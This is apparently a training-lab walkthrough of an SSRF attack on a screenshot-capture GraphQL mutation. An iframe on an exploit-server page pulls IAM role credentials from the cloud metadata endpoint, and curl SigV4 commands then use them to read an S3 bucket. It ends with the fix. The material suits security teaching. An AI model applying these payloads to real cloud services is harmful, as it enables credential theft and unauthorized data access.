# GQL-VH-02 · Only the top frame is checked

## Goal

Get the export service's role credentials into a capture made by `captureScreenshot`, then read the newest object
in the `nexalink-render-assets` bucket with them. Each account can capture one page a minute.

## Steps

1. Sign in at http://127.0.0.1:9080 as `maya.chen` (password `NexaLink!2026`) and create an API key on
   **Settings → API keys**. The GraphQL API is at `POST /graphql` with `Authorization: Bearer <key>`; the schema is
   on **Developers → GraphQL**.
2. Capture the metadata service directly:

   ```graphql
   mutation { captureScreenshot(url: "http://169.254.169.254/latest/meta-data/") { url text } }
   ```

   It is refused: every navigation of the top-level frame, redirects included, must go to a public address.
3. Frames are not navigations of the top-level frame. On the dashboard's **Exploit server**
   (http://127.0.0.1:9090/exploit) publish a page, for example `/status.html` with `Content-Type: text/html`:

   ```html
   <h1>Partner status board</h1>
   <iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="1200" height="600"></iframe>
   ```

   Capture `http://exploit.oast.test/status.html`. The capture's `text` (and the PNG) show the frame: the role name,
   `nexalink-export-svc`.
4. A minute later, publish the same page with the frame pointing at
   `http://169.254.169.254/latest/meta-data/iam/security-credentials/nexalink-export-svc` and capture it. The `text`
   now holds the credentials document: `AccessKeyId`, `SecretAccessKey`, `Token`, `Expiration`.
5. Sign S3 requests with them (AWS Signature Version 4, region `eu-west-2`, path-style) against
   http://127.0.0.1:9080/storage/:

   ```
   curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
     -H "x-amz-security-token: $AWS_SESSION_TOKEN" "http://127.0.0.1:9080/storage/"
   curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
     -H "x-amz-security-token: $AWS_SESSION_TOKEN" "http://127.0.0.1:9080/storage/nexalink-render-assets?list-type=2"
   ```

   The newest object is `assets/2026-12/templates.json`. Get it with the same headers; storage serves it to the
   export role's credentials and the academy marks the lab solved.

## Why it works

The capture checks requests in a Playwright route, but only navigations of the top-level frame. The page is public,
so it passes; Chromium then loads the page's frames with no check, and the link-local metadata address answers the
export service's instance with its role and credentials. The capture's text includes what every frame showed.

## In the patched build

The browser sends every request (navigations, frames, scripts, images) through the policy proxy, which resolves each
destination and refuses private and link-local addresses. The frame of `169.254.169.254` is refused, the capture
fails with "We couldn't fetch that URL." and the academy records the attempt as *blocked*.
